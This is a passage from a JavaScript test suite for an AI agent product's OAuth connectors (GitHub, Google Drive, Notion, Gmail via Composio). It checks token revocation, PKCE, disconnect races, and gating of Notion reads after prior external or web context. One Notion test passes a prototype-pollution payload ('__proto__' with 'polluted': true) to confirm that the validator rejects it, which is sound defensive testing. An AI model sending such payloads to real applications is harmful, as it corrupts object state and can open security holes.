  const chat = {
    createdAt: new Date(Date.now() - 40 * 86400000).toISOString(),
    messages: [
      { role: "assistant", connectorDataUsed: true, connectorDataAt: new Date(Date.now() - 35 * 86400000).toISOString(), content: "old" },
      { role: "assistant", connectorDataUsed: true, connectorDataAt: new Date(Date.now() - 5 * 86400000).toISOString(), content: "fresh" },
    ],
  };
  const removed = pruneExpiredGroundedResults(chat, Date.now(), { AGENT_CONNECTOR_THREAD_RETENTION_DAYS: "30" });
  assert.equal(removed, 1);
  assert.equal(chat.messages.length, 1);
  assert.equal(chat.messages[0].content, "fresh");
});

// ── P1-3: delete-request immediately calls disconnectAllForOwner (non-tombstone) ──
test("P1-3: POST /api/auth/account/delete-request revokes all connectors immediately without blocking on failure", async (t) => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-p13-"));
  t.after(() => fs.rm(dir, { recursive: true, force: true }));
  const userRepo = new FileUserRepository(path.join(dir, "users.json"));
  const authStore = new FileAuthStore(path.join(dir, "auth.json"));
  const pw = await hashPassword("ValidPass123!");
  const user = await userRepo.create({ fullName: "Del User", username: "deluser", email: "del@example.test", passwordHash: pw });
  await userRepo.update(user.id, { emailVerifiedAt: new Date().toISOString() }, { allowSystemFields: true });
  const freshUser = await userRepo.findById(user.id);

  let disconnectedOwner = null;
  let deleteAllCalled = false;
  const app = express();
  app.use(express.json());
  app.use((req, _res, next) => {
    req.user = freshUser;
    req.ownerId = freshUser.id;
    req.auth = { sessionId: "sess-del", user: freshUser };
    next();
  });
  app.use("/api/auth", createAuthRouter({
    userRepository: userRepo,
    authStore,
    agentService: {
      disconnectAllForOwner: async (ownerId) => {
        disconnectedOwner = ownerId;
        throw new Error("partial remote revoke error");
      },
      deleteAllByOwner: async () => { deleteAllCalled = true; },
    },
  }));
  const srv = app.listen(0, "127.0.0.1");
  await new Promise((r) => srv.once("listening", r));
  t.after(() => { srv.closeAllConnections?.(); srv.close(); });

  const res = await fetch(`http://127.0.0.1:${srv.address().port}/api/auth/account/delete-request`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ currentPassword: "ValidPass123!" }),
  });
  assert.equal(res.status, 200);
  assert.equal(disconnectedOwner, freshUser.id);
  assert.equal(deleteAllCalled, false, "must NOT tombstone during 14-day recovery window");
});

// ── P1-4, P2-3, P3-2: GitHub remote token revoke, ?manage=1 PKCE hop, DELETE /github alias, Drive mid-run disconnect ──
test("P1-4, P2-3, P3-2: GitHub revokes tokens, enforces PKCE on ?manage=1, supports DELETE /github, and Drive stops mid-pagination on disconnect", async (t) => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-p14-"));
  t.after(() => fs.rm(dir, { recursive: true, force: true }));
  const store = new DurableStore(dir, { cloud: false, scoped: true });
  const redis = createMemoryRedis();
  const revokedUrls = [];
  const authStore = new FileAuthStore(path.join(dir, "auth.json"));

  const gh = createGitHubConnector({
    env: {
      GITHUB_APP_ID: "12345",
      GITHUB_APP_SLUG: "helmer-test",
      GITHUB_APP_CLIENT_ID: "Iv1.test",
      GITHUB_APP_CLIENT_SECRET: "ghsec_test",
      GITHUB_APP_PRIVATE_KEY_BASE64: Buffer.from(generateTestPem()).toString("base64"),
      GITHUB_CALLBACK_URL: "https://helmeros.com/api/connectors/github/callback",
    },
    buildJobStore: store,
    redis,
    fetchFn: async (url, init = {}) => {
      if (init.method === "DELETE") {
        revokedUrls.push(url);
        return new Response(null, { status: 204 });
      }
      if (url.includes("/login/oauth/access_token")) return jsonRes({ access_token: "ghu_temp_123" });
      if (url.includes("/user/installations")) return jsonRes({ installations: [{ id: 77, app_id: 12345, account: { login: "octo", id: 1, type: "User" }, repository_selection: "all" }] });
      if (url.includes("/access_tokens")) return jsonRes({ token: "ghs_inst_123", expires_at: new Date(Date.now() + 3600_000).toISOString() });
      return jsonRes({}, 404);
    },
  });

  await gh.verifyAndConnectFromCode({ ownerId: "u-gh", code: "c1", codeVerifier: generatePkcePair().codeVerifier });
  assert.ok(revokedUrls.some((u) => u.includes("/applications/Iv1.test/token")), "temporary userAccessToken revoked");
  await gh.getInstallationAccessToken("u-gh");
  const disc = await gh.disconnect("u-gh");
  assert.equal(disc.remoteRevoked, true);
  assert.ok(revokedUrls.some((u) => u.endsWith("/installation/token")), "installation token revoked");

  // P2-3 + P3-2 router checks
  let abortedConnector = null;
  let user = makeUser("u-gh-router", "en");
  const app = express();
  app.use(express.json());
  app.use((req, _res, next) => {
    req.user = user;
    req.ownerId = user.id;
    req.auth = { sessionId: "s1", user };
    next();
  });
  app.use("/api/connectors", createConnectorsRouter({
    githubConnector: gh,
    authStore,
    agentService: { abortRunsForConnector: async (_o, c) => { abortedConnector = c; return { aborted: 1 }; } },
  }));
  const srv = app.listen(0, "127.0.0.1");
  await new Promise((r) => srv.once("listening", r));
  t.after(() => { srv.closeAllConnections?.(); srv.close(); });
  const base = `http://127.0.0.1:${srv.address().port}`;

  // ?manage=1 with code on step="install" MUST redirect to OAuth+PKCE (never exchange without PKCE)
  const connRes = await fetch(`${base}/api/connectors/github/connect?manage=1`, { redirect: "manual" });
  const loc = new URL(connRes.headers.get("location"));
  const state = loc.searchParams.get("state");
  const cbRes = await fetch(`${base}/api/connectors/github/callback?state=${encodeURIComponent(state)}&code=direct_code&installation_id=77`, {
    headers: { Cookie: `${GITHUB_OAUTH_STATE_COOKIE}=${encodeURIComponent(state)}` },
    redirect: "manual",
  });
  assert.equal(cbRes.status, 302);
  assert.ok(cbRes.headers.get("location").includes("code_challenge_method=S256"));

  // DELETE /api/connectors/github alias disconnects & aborts active Agent runs
  const delRes = await fetch(`${base}/api/connectors/github`, {
    method: "DELETE",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({}),
  });
  assert.equal(delRes.status, 200);
  assert.equal((await delRes.json()).disconnected, true);
  assert.equal(abortedConnector, "github");

  // Drive mid-pagination disconnect stops immediately
  let pageCount = 0;
  const drv = createGoogleDriveConnector({
    env: {
      GOOGLE_DRIVE_CLIENT_ID: "cid",
      GOOGLE_DRIVE_CLIENT_SECRET: "csec",
      GOOGLE_DRIVE_REDIRECT_URI: "https://helmeros.com/api/connectors/google-drive/callback",
    },
    buildJobStore: store,
    redis,
    encryptionKey: Buffer.alloc(32, 3),
    fetchFn: async (url) => {
      if (url === "https://oauth2.googleapis.com/token") return jsonRes({ access_token: "at_1", expires_in: 3600, refresh_token: "rt_1", scope: "https://www.googleapis.com/auth/drive.file" });
      if (url.includes("/oauth2/v2/userinfo")) return jsonRes({ email: "d@example.test" });
      if (url.includes("/drive/v3/files/folder_1234567890")) {
        return jsonRes({ id: "folder_1234567890", name: "Docs", mimeType: "application/vnd.google-apps.folder" });
      }
      if (url.includes("/drive/v3/files?")) {
        pageCount += 1;
        await drv.disconnect("u-drv");
        return jsonRes({ files: [], nextPageToken: "page_2" });
      }
      return jsonRes({ ok: true });
    },
  });
  await drv.exchangeCodeAndConnect({ ownerId: "u-drv", code: "c", codeVerifier: generatePkcePair().codeVerifier });
  await drv.addAuthorizedFiles("u-drv", [{ fileId: "folder_1234567890", name: "Docs", mimeType: "application/vnd.google-apps.folder" }]);
  await assert.rejects(() => drv.listFolderFiles("u-drv", "folder_1234567890"), { code: "GOOGLE_DRIVE_NOT_CONNECTED" });
  assert.equal(pageCount, 1);
});

// ── P2-1, P2-2, P2-4, P2-6: Notion refresh + dual revoke, fail-closed OAuth state, eval fallback, no dup text, deep JSON block ──
test("P2-1, P2-2, P2-4, P2-6: Notion refresh rotation, dual token revoke, eval/503 OAuth state, compact blocks, and recursive JSON validation", async (t) => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-p2n-"));
  t.after(() => fs.rm(dir, { recursive: true, force: true }));
  const store = new DurableStore(dir, { cloud: false, scoped: true });

  // P2-2: fail-closed 503 when neither redis nor authStore available
  const noStoreNotion = createNotionConnector({
    env: { NOTION_CLIENT_ID: "cid", NOTION_CLIENT_SECRET: "csec" },
    appUrl: "https://helmeros.com",
    encryptionKey: Buffer.alloc(32, 4),
  });
  await assert.rejects(
    () => noStoreNotion.saveOAuthState({ state: "st_1234567890abcdef", userId: "u1" }),
    { code: "EXECUTION_UNAVAILABLE", status: 503 }
  );

  // P2-2: eval fallback when getDel is missing
  const evalRedis = createMemoryRedis();
  delete evalRedis.getDel;
  const evalNotion = createNotionConnector({
    env: { NOTION_CLIENT_ID: "cid", NOTION_CLIENT_SECRET: "csec" },
    appUrl: "https://helmeros.com",
    redis: evalRedis,
    encryptionKey: Buffer.alloc(32, 4),
  });
  await evalNotion.saveOAuthState({ state: "st_eval_1234567890", userId: "u-eval" });
  const consumed = await evalNotion.consumeOAuthState("st_eval_1234567890");
  assert.equal(consumed.userId, "u-eval");
  assert.equal(await evalNotion.consumeOAuthState("st_eval_1234567890"), null);

  // P2-1 + P2-4 + P2-6
  const revokedTokens = [];
  let searchCall = 0;
  let createCalls = 0;
  let refreshMode = "ok";
  const notion = createNotionConnector({
    env: { NOTION_CLIENT_ID: "cid", NOTION_CLIENT_SECRET: "csec" },
    appUrl: "https://helmeros.com",
    buildJobStore: store,
    encryptionKey: Buffer.alloc(32, 5),
    fetchFn: async (url, init = {}) => {
      if (url === NOTION_OAUTH_TOKEN_URL) {
        const body = JSON.parse(init.body);
        if (body.grant_type === "refresh_token") {
          if (refreshMode === "fail") return jsonRes({ error: "invalid_grant" }, 400);
          return jsonRes({ access_token: "ntn_access_v2", refresh_token: "ntn_refresh_v2" });
        }
        return jsonRes({ access_token: "ntn_access_v1", refresh_token: "ntn_refresh_v1", workspace_id: "ws_1" });
      }
      if (url === NOTION_OAUTH_REVOKE_URL) {
        revokedTokens.push(JSON.parse(init.body).token);
        return jsonRes({ ok: true });
      }
      if (url === `${NOTION_API_BASE}/search`) {
        searchCall += 1;
        if (searchCall === 1) return jsonRes({ message: "expired" }, 401);
        assert.equal(init.headers.Authorization, "Bearer ntn_access_v2");
        return jsonRes({ results: [], has_more: false });
      }
      if (url === `${NOTION_API_BASE}/pages` && init.method === "POST") {
        createCalls += 1;
        return jsonRes({ message: "expired" }, 401);
      }
      if (url.startsWith(`${NOTION_API_BASE}/blocks/${BLOCK_ID}/children`)) {
        return jsonRes({
          results: [{ id: "b1", type: "paragraph", has_children: false, paragraph: { rich_text: [{ plain_text: "Unique text" }] } }],
          has_more: false,
        });
      }
      return jsonRes({}, 404);
    },
  });

  await notion.exchangeCodeAndConnect({ ownerId: "u-n", code: "abc" });
  // 401 on read rotates token and retries once
  await notion.search("u-n", { query: "test" });
  assert.equal(searchCall, 2);

  // P2-4: getBlockChildren omits redundant combined text field
  const blocksRes = await notion.getBlockChildren("u-n", { blockId: BLOCK_ID });
  assert.equal("text" in blocksRes, false);
  assert.equal(blocksRes.blocks[0].text, "Unique text");

  // P2-6: recursive prototype-pollution and nesting depth (>8) rejected
  const deepObj = { a: { b: { c: { d: { e: { f: { g: { h: { i: { j: 1 } } } } } } } } } };
  await assert.rejects(() => notion.queryDatabase("u-n", { databaseId: DB_ID, filter: deepObj }), { code: "VALIDATION_ERROR" });
  const nestedProto = JSON.parse('{"and":[{"__proto__":{"polluted":true}}]}');
  await assert.rejects(() => notion.queryDatabase("u-n", { databaseId: DB_ID, filter: nestedProto }), { code: "VALIDATION_ERROR" });

  // P2-1: 401 on mutating write does NOT auto-retry write
  await assert.rejects(() => notion.createPage("u-n", { parentType: "page_id", parentId: PAGE_ID, title: "T" }), { code: "NOTION_TOKEN_REFRESHED" });
  assert.equal(createCalls, 1);

  // P2-1: disconnect revokes BOTH rotated accessToken and refreshToken
  await notion.disconnect("u-n");
  assert.ok(revokedTokens.includes("ntn_access_v2"));
  assert.ok(revokedTokens.includes("ntn_refresh_v2"));

  // invalid_grant refresh marks needs_reauth
  searchCall = 0;
  refreshMode = "fail";
  await notion.exchangeCodeAndConnect({ ownerId: "u-n2", code: "def" });
  await assert.rejects(() => notion.search("u-n2", { query: "x" }), { code: "NOTION_NEEDS_REAUTH" });
  assert.equal((await notion.getStatus("u-n2")).status, "needs_reauth");
});

// ── P0-3 UX: Cross-connector blocked system instruction only when Notion IS connected ──
test("P0-3 UX: injects cross-connector block explanation only when Notion is connected and blocked by prior external/web context", async (t) => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-p03-ux-"));
  t.after(() => fs.rm(dir, { recursive: true, force: true }));
  const buildJobStore = new DurableStore(dir, { cloud: false, scoped: true });
  const chatRepository = new FileChatRepository(path.join(dir, "chats.json"), null, { cloud: false });
  await chatRepository.ensure();
  const ownerId = randomUUID();
  const user = makeUser(ownerId, "en");

  let notionConnected = true;
  const capturedSystemInstructions = [];

  const service = createAgentService({
    buildJobStore,
    chatRepository,
    approvalSecret: "p03-ux-test-secret-1234567890",
    notionConnector: {
      getStatus: async () => (notionConnected
        ? { connected: true, status: "connected", configured: true }
        : { connected: false, status: "disconnected", configured: true }),
      search: async () => ({ count: 0, results: [] }),
    },
    gmailConnector: {
      getStatus: async () => ({ connected: true, status: "connected", configured: true }),
    },
    getVertexClientFn: () => ({
      models: {
        generateContent: async (req) => {
          const sys = typeof req?.config?.systemInstruction === "string"
            ? req.config.systemInstruction
            : (req?.config?.systemInstruction?.parts?.map((p) => p?.text || "").join("\n") || "");
          capturedSystemInstructions.push(sys);
          return { text: JSON.stringify(makeTurn({ summary: "Handled.", done: true })) };
        },
      },
    }),
  });
  t.after(() => service.shutdown());

  const threadWithGmail = await chatRepository.saveChat({
    ownerId,
    scope: "agent",
    title: "Prior Gmail thread",
    messages: [{ role: "assistant", type: "agent_run", content: "Checked Gmail", usedConnectors: ["gmail"], agentRun: { usedConnectors: ["gmail"] } }],
  });

  // Case 1: Notion IS connected + thread has Gmail read + explicitNotion = false -> addendum MUST be injected
  const r1 = await service.startRun({
    ownerId,
    threadId: threadWithGmail.id,
    prompt: "Search my Notion workspace for plan.",
    idempotencyKey: "p03-ux-conn-00001",
    language: "en",
    user,
  });
  const d1 = await waitForStatus(service, ownerId, r1.run.runId, "completed");
  assert.equal(d1.status, "completed");
  assert.ok(capturedSystemInstructions[0].includes("Notion IS connected for this user"), "must explain Notion IS connected");
  assert.ok(capturedSystemInstructions[0].includes("Do NOT say Notion is disconnected"), "must forbid saying Notion is disconnected");
  assert.ok(capturedSystemInstructions[0].includes("@Notion"), "must suggest @Notion");

  // Case 2: Notion is NOT connected -> cross-connector block instruction MUST NOT be injected
  notionConnected = false;
  capturedSystemInstructions.length = 0;
  const r2 = await service.startRun({
    ownerId,
    threadId: threadWithGmail.id,
    prompt: "Search my Notion workspace for plan.",
    idempotencyKey: "p03-ux-disconn-001",
    language: "en",
    user,
  });
  const d2 = await waitForStatus(service, ownerId, r2.run.runId, "completed");
  assert.equal(d2.status, "completed");
  assert.ok(!capturedSystemInstructions[0].includes("Notion IS connected for this user"), "must NOT inject block addendum when Notion is disconnected");
  assert.ok(!capturedSystemInstructions[0].includes("temporarily blocked for automatic reads"), "must NOT mention temporary block when disconnected");
});

function makeTranslator(lang) {
  return (key, params = {}) => {
    const parts = String(key).split(".");
    let cur = TRANSLATIONS[lang];
    for (const p of parts) {
      cur = cur && typeof cur === "object" ? cur[p] : undefined;
    }
    if (typeof cur !== "string") return key;
    return cur.replace(/\{(\w+)\}/g, (_m, name) => (params[name] !== undefined ? String(params[name]) : `{${name}}`));
  };
}

// ── Astra P1-1: Notion refresh race (success & needs_reauth) never resurrects disconnected state ──
test("Astra P1-1: cross-replica Notion refresh (both success and invalid_grant) never overwrites disconnect", async (t) => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-astra-p11-"));
  const lockA = path.join(dir, "lockA");
  const lockB = path.join(dir, "lockB");
  await fs.mkdir(lockA);
  await fs.mkdir(lockB);
  t.after(() => fs.rm(dir, { recursive: true, force: true }));

  const store = new DurableStore(path.join(dir, "store"), { cloud: false, scoped: true });
  const redis = createMemoryRedis();
  let releaseRefresh = null;
  let refreshStarted = null;
  let refreshMode = "ok";
  const ownerId = "u-race-p11";

  const notionA = createNotionConnector({
    env: { NOTION_CLIENT_ID: "cid", NOTION_CLIENT_SECRET: "csec" },
    appUrl: "https://helmeros.com",
    buildJobStore: store,
    redis,
    lockDir: lockA,
    encryptionKey: Buffer.alloc(32, 11),
    fetchFn: async (url, init = {}) => {
      if (url === NOTION_OAUTH_TOKEN_URL) {
        const body = JSON.parse(init.body);
        if (body.grant_type === "refresh_token") {
          refreshStarted?.();
          await new Promise((r) => { releaseRefresh = r; });
          if (refreshMode === "fail") return jsonRes({ error: "invalid_grant" }, 400);
          return jsonRes({ access_token: "ntn_new_ok", refresh_token: "ntn_ref_ok" });
        }
        return jsonRes({ access_token: "ntn_v1", refresh_token: "ntn_r1", workspace_id: "ws_1" });
      }
      if (url === `${NOTION_API_BASE}/search`) return jsonRes({ message: "expired" }, 401);
      if (url === NOTION_OAUTH_REVOKE_URL) return jsonRes({ ok: true });
      return jsonRes({}, 404);
    },
  });
  const notionB = createNotionConnector({
    env: { NOTION_CLIENT_ID: "cid", NOTION_CLIENT_SECRET: "csec" },
    appUrl: "https://helmeros.com",
    buildJobStore: store,
    redis,
    lockDir: lockB,
    encryptionKey: Buffer.alloc(32, 11),
    fetchFn: async (url) => (url === NOTION_OAUTH_REVOKE_URL ? jsonRes({ ok: true }) : jsonRes({}, 404)),
  });

  // 1. Delayed successful refresh vs disconnect
  await notionA.exchangeCodeAndConnect({ ownerId, code: "c1" });
  const started1 = new Promise((r) => { refreshStarted = r; });
  const searchPromise1 = notionA.search(ownerId, { query: "q" }).catch((err) => err);
  await started1;
  await notionB.disconnect(ownerId);
  releaseRefresh();
  const res1 = await searchPromise1;
  assert.equal(res1?.code, "NOTION_NOT_CONNECTED");
  assert.equal((await notionA.getStatus(ownerId)).status, "disconnected");
  assert.equal((await notionB.getStatus(ownerId)).status, "disconnected");

  // 2. Delayed invalid_grant (needs_reauth) refresh vs disconnect
  refreshMode = "fail";
  await notionA.exchangeCodeAndConnect({ ownerId, code: "c2" });
  const started2 = new Promise((r) => { refreshStarted = r; });
  const searchPromise2 = notionA.search(ownerId, { query: "q2" }).catch((err) => err);
  await started2;
  await notionB.disconnect(ownerId);
  releaseRefresh();
  const res2 = await searchPromise2;
  assert.equal(res2?.code, "NOTION_NOT_CONNECTED");
  assert.equal((await notionA.getStatus(ownerId)).status, "disconnected");
  assert.equal((await notionB.getStatus(ownerId)).status, "disconnected");
});

// ── Astra P1-2, P1-3 UI, P3: 10 long Cc recipients, distinct statuses, 5-lang Notion changeSpec ──
test("Astra P1-2, P1-3 UI, P3: Gmail card shows all 10 long Cc verbatim; distinct status labels; 5-language Notion summaries", () => {
  const dom = new JSDOM("<!doctype html><html><body></body></html>");
  const prevDoc = globalThis.document;
  globalThis.document = dom.window.document;
  try {
    // P1-2: 10 long valid Cc addresses (well over 400 chars combined)
    const longCcs = Array.from({ length: 10 }, (_, i) => `very.long.department.recipient.alias.${String(i + 1).padStart(2, "0")}@enterprise-subdomain.example.org`);
    assert.ok(longCcs.join(", ").length > 600);
    const gmailAction = {
      actionId: "a-gmail-10cc",
      kind: "external_tool",
      toolName: "gmail_send_email",
      connector: "gmail",
      status: "pending",
      titleKey: "agent.approvals.gmailWrite.actions.sendEmail",
      approvalToken: "tok_test_123",
      preview: {
        kind: "gmail_write",
        actionType: "sendEmail",
        toList: ["lead@enterprise-subdomain.example.org"],
        ccList: longCcs,
        bccList: ["audit@enterprise-subdomain.example.org"],
        subject: "Board packet",
        bodyPreview: "Draft summary",
      },
    };
    const cardEl = renderA2UIApprovalCard({}, gmailAction, { t: makeTranslator("en"), onApprove: () => {}, onReject: () => {} });
    const text = cardEl.textContent || "";
    for (const addr of longCcs) {
      assert.ok(text.includes(addr), `Missing Cc address in rendered card: ${addr}`);
    }
    assert.ok(text.includes("audit@enterprise-subdomain.example.org"), "Missing Bcc address");

    // P1-3 UI: executing, failed, unknown_outcome, expired NEVER render success label
    const enT = makeTranslator("en");
    for (const [st, expectedText] of [
      ["executing", enT("agent.approvals.gmailWrite.executingStatus")],
      ["failed", enT("agent.approvals.gmailWrite.failedStatus")],
      ["unknown_outcome", enT("agent.approvals.gmailWrite.unknownOutcomeStatus")],
      ["expired", enT("agent.approvals.gmailWrite.expiredStatus")],
      ["executed", enT("agent.approvals.gmailWrite.approvedStatus")],
    ]) {
      const statusEl = renderA2UIApprovalCard({}, { ...gmailAction, status: st }, { t: enT, onApprove: () => {}, onReject: () => {} });
      assert.equal(statusEl.textContent?.trim(), expectedText);
      if (st !== "executed") {
        assert.ok(!statusEl.textContent?.includes(enT("agent.approvals.gmailWrite.approvedStatus")), `status ${st} must NOT show success label`);
      }
    }

    // P3: Notion changeSpec localized across all 5 languages (no hardcoded English strings)
    const notionAction = {
      actionId: "a-notion-i18n",
      kind: "external_tool",
      toolName: "notion_create_page",
      connector: "notion",
      status: "pending",
      titleKey: "agent.approvals.notionWrite.actions.createPage",
      approvalToken: "tok_notion_1",
      preview: {
        kind: "notion_write",
        actionType: "createPage",
        target: PAGE_ID,
        title: "Plan",
        changeSpec: { op: "createChildPage", hasProperties: true, blockCount: 2, fields: [] },
        changeSummary: "New child page · with properties · +2 block(s)",
      },
    };
    for (const lang of LANGUAGES) {
      const tFn = makeTranslator(lang);
      const nEl = renderA2UIApprovalCard({}, notionAction, { t: tFn, onApprove: () => {}, onReject: () => {} });
      const nText = nEl.textContent || "";
      assert.ok(nText.includes(tFn("agent.approvals.notionWrite.changeSummary.newChildPage")), `${lang} missing localized newChildPage`);
      assert.ok(nText.includes(tFn("agent.approvals.notionWrite.changeSummary.withProperties")), `${lang} missing localized withProperties`);
      assert.ok(nText.includes(tFn("agent.approvals.notionWrite.changeSummary.plusBlocks", { count: 2 })), `${lang} missing localized plusBlocks`);
      if (lang !== "en") {
        assert.ok(!nText.includes("New child page"), `${lang} leaked English string`);
      }
    }
  } finally {
    globalThis.document = prevDoc;
  }
});

// ── Astra P1-4: Redis outage disconnect on Replica A -> Redis recovers -> Replica B sees disconnected & clears cache; GitHub repo cache check ──
test("Astra P1-4: multi-replica disconnect sync after Redis recovery across all 4 connectors and GitHub repo cache invalidation", async (t) => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-astra-p14-"));
  t.after(() => fs.rm(dir, { recursive: true, force: true }));
  const store = new DurableStore(dir, { cloud: false, scoped: true });
  const redis = createMemoryRedis();
  const ownerId = "u-p14-sync";

  // 1. Notion
  const nA = createNotionConnector({
    env: { NOTION_CLIENT_ID: "cid", NOTION_CLIENT_SECRET: "csec" },
    appUrl: "https://helmeros.com", buildJobStore: store, redis, lockDir: path.join(dir, "nlA"), encryptionKey: Buffer.alloc(32, 21),
    fetchFn: async (url) => (url === NOTION_OAUTH_TOKEN_URL ? jsonRes({ access_token: "ntn_1", refresh_token: "ntn_r1" }) : jsonRes({ ok: true })),
  });
  const nB = createNotionConnector({
    env: { NOTION_CLIENT_ID: "cid", NOTION_CLIENT_SECRET: "csec" },
    appUrl: "https://helmeros.com", buildJobStore: store, redis, lockDir: path.join(dir, "nlB"), encryptionKey: Buffer.alloc(32, 21),
    fetchFn: async () => jsonRes({ ok: true }),
  });
  await nA.exchangeCodeAndConnect({ ownerId, code: "c" });
  const staleNotionRedis = new Map(redis.kv);
  redis.isReady = false;
  const nd = await nA.disconnect(ownerId);
  assert.equal(nd.cacheSyncPending, true);
  // Restore Redis with stale pre-disconnect entry
  redis.kv.clear();
  for (const [k, v] of staleNotionRedis.entries()) redis.kv.set(k, v);
  redis.isReady = true;
  assert.equal((await nB.getStatus(ownerId)).connected, false);
  const rawNMarker = await store.read(`notion-connectors/${(await import("node:crypto")).createHash("sha256").update(ownerId).digest("hex")}`);
  assert.equal(rawNMarker.cacheSyncPending, false);

  // 2. GitHub + 120s repo-list cache bound to connectionVersion & installationId
  const ghPemB64 = Buffer.from(generateTestPem()).toString("base64");
  const ghEnv = { GITHUB_APP_ID: "123", GITHUB_APP_SLUG: "helmer", GITHUB_APP_CLIENT_ID: "Iv1.x", GITHUB_APP_CLIENT_SECRET: "sec", GITHUB_APP_PRIVATE_KEY_BASE64: ghPemB64, GITHUB_CALLBACK_URL: "https://helmeros.com/api/connectors/github/callback" };
  const ghFetch = async (url, init = {}) => {
    if (init.method === "DELETE") return new Response(null, { status: 204 });
    if (url.includes("/login/oauth/access_token")) return jsonRes({ access_token: "ghu_1" });
    if (url.includes("/user/installations")) return jsonRes({ installations: [{ id: 55, app_id: 123, account: { login: "octo", id: 1, type: "User" }, repository_selection: "all" }] });
    if (url.includes("/access_tokens")) return jsonRes({ token: "ghs_1", expires_at: new Date(Date.now() + 3600_000).toISOString() });
    if (url.includes("/installation/repositories")) return jsonRes({ total_count: 1, repositories: [{ owner: { login: "octo" }, name: "secret-repo", full_name: "octo/secret-repo", private: true, default_branch: "main", html_url: "https://github.com/octo/secret-repo" }] });
    return jsonRes({}, 404);
  };
  const ghA = createGitHubConnector({ env: ghEnv, buildJobStore: store, redis, lockDir: path.join(dir, "glA"), encryptionKey: Buffer.alloc(32, 22), fetchFn: ghFetch });
  const ghB = createGitHubConnector({ env: ghEnv, buildJobStore: store, redis, lockDir: path.join(dir, "glB"), encryptionKey: Buffer.alloc(32, 22), fetchFn: ghFetch });
  await ghA.verifyAndConnectFromCode({ ownerId, code: "c", codeVerifier: generatePkcePair().codeVerifier });
  const warmRepos = await ghA.getCachedRepos(ownerId);
  assert.equal(Array.isArray(warmRepos), true);
  await ghA.listRepos(ownerId);
  assert.equal((await ghA.getCachedRepos(ownerId)).length, 1);
  const staleGhRedis = new Map(redis.kv);
  redis.isReady = false;
  await ghA.disconnect(ownerId);
  redis.kv.clear();
  for (const [k, v] of staleGhRedis.entries()) redis.kv.set(k, v);
  redis.isReady = true;
  assert.equal(await ghB.isConnected(ownerId), false);
  assert.equal((await ghB.getCachedRepos(ownerId)).length, 0);

  // 3. Google Drive
  const drEnv = { GOOGLE_DRIVE_CLIENT_ID: "cid", GOOGLE_DRIVE_CLIENT_SECRET: "csec", GOOGLE_DRIVE_REDIRECT_URI: "https://helmeros.com/api/connectors/google-drive/callback" };
  const drFetch = async (url) => {
    if (url === "https://oauth2.googleapis.com/token") return jsonRes({ access_token: "at", expires_in: 3600, refresh_token: "rt", scope: "https://www.googleapis.com/auth/drive.file" });
    if (url.includes("/oauth2/v2/userinfo")) return jsonRes({ email: "d@example.test" });
    return jsonRes({ ok: true });
  };
  const drA = createGoogleDriveConnector({ env: drEnv, buildJobStore: store, redis, lockDir: path.join(dir, "dlA"), encryptionKey: Buffer.alloc(32, 23), fetchFn: drFetch });
  const drB = createGoogleDriveConnector({ env: drEnv, buildJobStore: store, redis, lockDir: path.join(dir, "dlB"), encryptionKey: Buffer.alloc(32, 23), fetchFn: drFetch });
  await drA.exchangeCodeAndConnect({ ownerId, code: "c", codeVerifier: generatePkcePair().codeVerifier });
  const staleDrRedis = new Map(redis.kv);
  redis.isReady = false;
  await drA.disconnect(ownerId);
  redis.kv.clear();
  for (const [k, v] of staleDrRedis.entries()) redis.kv.set(k, v);
  redis.isReady = true;
  assert.equal(await drB.isConnected(ownerId), false);

  // 4. Composio Gmail
  const gmEnv = { COMPOSIO_API_KEY: "cmp_key_test_1234567890", COMPOSIO_GMAIL_CALLBACK_URL: "https://helmeros.com/api/connectors/gmail/callback" };
  const gmFetch = async (url, init = {}) => {
    if (url.endsWith("/tool_router/session") && init.method === "POST") return jsonRes({ session_id: "sess_p14" });
    if (url.endsWith("/link")) return jsonRes({ redirect_url: "https://connect.composio.dev/link/1", connected_account_id: "ca_p14" });
    if (url.includes("/connected_accounts?")) return jsonRes({ items: [{ id: "ca_p14", status: "ACTIVE", toolkit: { slug: "gmail" } }] });
    return jsonRes({ ok: true });
  };
  const gmA = createComposioConnector({ env: gmEnv, buildJobStore: store, redis, lockDir: path.join(dir, "cmlA"), encryptionKey: Buffer.alloc(32, 24), fetchImpl: gmFetch });
  const gmB = createComposioConnector({ env: gmEnv, buildJobStore: store, redis, lockDir: path.join(dir, "cmlB"), encryptionKey: Buffer.alloc(32, 24), fetchImpl: gmFetch });
  const lk = await gmA.createConnectLink(ownerId, { state: "state_1234567890abcdef" });
  await gmA.verifyAndConnect({ ownerId, composioSessionId: lk.composioSessionId, connectedAccountId: lk.connectedAccountId });
  const staleGmRedis = new Map(redis.kv);
  redis.isReady = false;
  await gmA.disconnect(ownerId);
  redis.kv.clear();
  for (const [k, v] of staleGmRedis.entries()) redis.kv.set(k, v);
  redis.isReady = true;
  assert.equal(await gmB.isConnected(ownerId), false);
});

// ── Astra P2-2 & P2-3: Composio empty-scope fail-closed & session connected_accounts binding ──
test("Astra P2-2 & P2-3: Composio rejects empty scopes under enforceMinScopes and binds connected_accounts on session refresh", async (t) => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-astra-p22-"));
  t.after(() => fs.rm(dir, { recursive: true, force: true }));
  const store = new DurableStore(dir, { cloud: false, scoped: true });
  const sessionBodies = [];
  let accountStatusScopes = [];
  let revoked = 0;

  const conn = createComposioConnector({
    env: {
      COMPOSIO_API_KEY: "cmp_key_test_1234567890",
      COMPOSIO_GMAIL_CALLBACK_URL: "https://helmeros.com/api/connectors/gmail/callback",
      COMPOSIO_GMAIL_ENFORCE_MIN_SCOPES: "true",
    },
    buildJobStore: store,
    encryptionKey: Buffer.alloc(32, 25),
    fetchImpl: async (url, init = {}) => {
      if (url.endsWith("/tool_router/session") && init.method === "POST") {
        sessionBodies.push(JSON.parse(init.body));
        return jsonRes({ session_id: `sess_${sessionBodies.length}` });
      }
      if (url.endsWith("/link")) return jsonRes({ redirect_url: "https://connect.composio.dev/link/2", connected_account_id: "ca_acct_2" });
